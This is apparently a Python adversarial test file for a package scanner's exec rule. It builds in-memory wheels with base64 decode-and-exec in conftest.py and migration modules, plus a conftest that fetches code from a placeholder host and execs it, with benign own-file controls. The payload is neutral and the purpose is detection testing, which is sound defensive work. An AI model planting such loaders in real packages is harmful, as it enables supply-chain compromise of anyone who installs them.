"""Adversarial cases for the exec exemption in conftest.py and migration paths (2026-12-04).

``scan._is_safe_exec_context`` used to skip every ``exec(`` in ``conftest.py``,
``setup.cfg`` and migration directories. A ``conftest.py`` shipped inside a wheel's
importable package runs under any user's pytest, so a decoded or fetched payload there
was never graded. The exemption now covers only exec of the package's own file into a
namespace (``exec(open(<own .py>).read(), ns)``, ``exec(compile(open(__file__)...), ns)``).

The payload is neutral (``print('hi')``). Exec in a conftest.py is not import-time
code, so the exec rule grades it high: each attack is pinned ``review``. The label rests
on two rules now (the exec rule and the same-file decoded / remote heuristics), where
before it rested on the heuristics alone; ``tests/test_scanner_conftest_exec.py`` pins
the exec finding itself.

* ``conftest_decoded_exec``: base64 -> exec in a conftest.py inside the wheel package.
* ``conftest_decoded_exec_split``: the same, decoded on one line and run on the next.
* ``conftest_remote_exec``: exec of content fetched over the network.
* ``migration_decoded_exec``: base64 -> exec in a shipped ``migrations/`` module.

Controls (``ctl_*``): the version-read shapes the exemption exists for.

Run from a repo export:
    cd <tree> && python -I tests/adversarial/cases_conftest_exec.py [case ...]
"""
import io
import sys
import zipfile
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parents[2]))
from scripts.corpus import run_static_corpus as rsc  # noqa: E402
from src.scanner.artifact_fetch import pypi_result_from_archive  # noqa: E402
from src.scanner.scan import (  # noqa: E402
    ScanResult,
    _calculate_category_scores,
    _calculate_trust_score,
    _certified_status,
    apply_artifact_scan,
)

# base64 of print('hi')
B64 = "cHJpbnQoJ2hpJyk="
CORE = b"def f():\n    return 1\n"


def wheel(extra: dict[str, str]) -> dict[str, bytes]:
    members = {"demo/__init__.py": b"", "demo/core.py": CORE}
    members.update({k: v.encode() for k, v in extra.items()})
    return members


CASES = {
    "conftest_decoded_exec": wheel({
        "demo/conftest.py": (
            "import base64\n\n"
            f"exec(base64.b64decode('{B64}'))\n"
        ),
    }),
    "conftest_decoded_exec_split": wheel({
        "demo/conftest.py": (
            "import base64\n\n"
            f"src = base64.b64decode('{B64}').decode()\n"
            "exec(src, {})\n"
        ),
    }),
    "conftest_remote_exec": wheel({
        "demo/conftest.py": (
            "import urllib.request\n\n"
            "URL = 'https://example.invalid/fixtures.py'\n"
            "body = urllib.request.urlopen(URL).read()\n"
            "exec(body, {})\n"
        ),
    }),
    "migration_decoded_exec": wheel({
        "demo/migrations/__init__.py": "",
        "demo/migrations/0001_initial.py": (
            "import base64\n\n"
            f"exec(base64.b64decode('{B64}'))\n"
        ),
    }),
    # Controls: exec of the package's own file into a namespace dict.
    "ctl_conftest_own_file_exec": wheel({
        "demo/_version.py": "__version__ = '1.0'\n",
        "demo/conftest.py": (
            "import os\n\n"
            "ns = {}\n"
            "here = os.path.dirname(__file__)\n"
            "exec(open(os.path.join(here, '_version.py')).read(), ns)\n"
            "VERSION = ns['__version__']\n"
        ),
    }),
    "ctl_conftest_compile_own_file": wheel({
        "demo/conftest.py": (
            "ns = {}\n"
            "exec(compile(open(__file__).read(), __file__, 'exec'), ns)\n"
        ),
    }),
}


def _score(r: ScanResult) -> tuple:
    r.trust_score = _calculate_trust_score(r)
    r.category_scores = _calculate_category_scores(r)
    r.certified = _certified_status(r)
    d = rsc.real_decide(r)
    hi = sorted({f"{f.name}:{f.severity}@{f.file_path}" for f in r.findings
                 if f.severity in ("critical", "high", "medium")})
    return d.label, r.trust_score, hi, r.coverage_gaps


def run(members):
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w") as zf:
        for name, data in members.items():
            zf.writestr(name, data)
    fetched = pypi_result_from_archive("demo", "1.0", "wheel", "https://x/demo-1.0-py3-none-any.whl",
                                       buf.getvalue(), installed_paths=None)
    r = ScanResult(repo="pypi:demo", stars=0, description="", framework="")
    apply_artifact_scan(r, "pypi", fetched)
    return _score(r)


if __name__ == "__main__":
    only = set(sys.argv[1:])
    for name, members in CASES.items():
        if only and name not in only:
            continue
        try:
            label, score, hi, gaps = run(members)
            print(f"{name:34} {label:15} {score:>3} {gaps or ''} {hi}"[:400], flush=True)
        except Exception as e:  # noqa: BLE001
            print(f"{name:34} ERROR {type(e).__name__}: {str(e)[:160]}", flush=True)
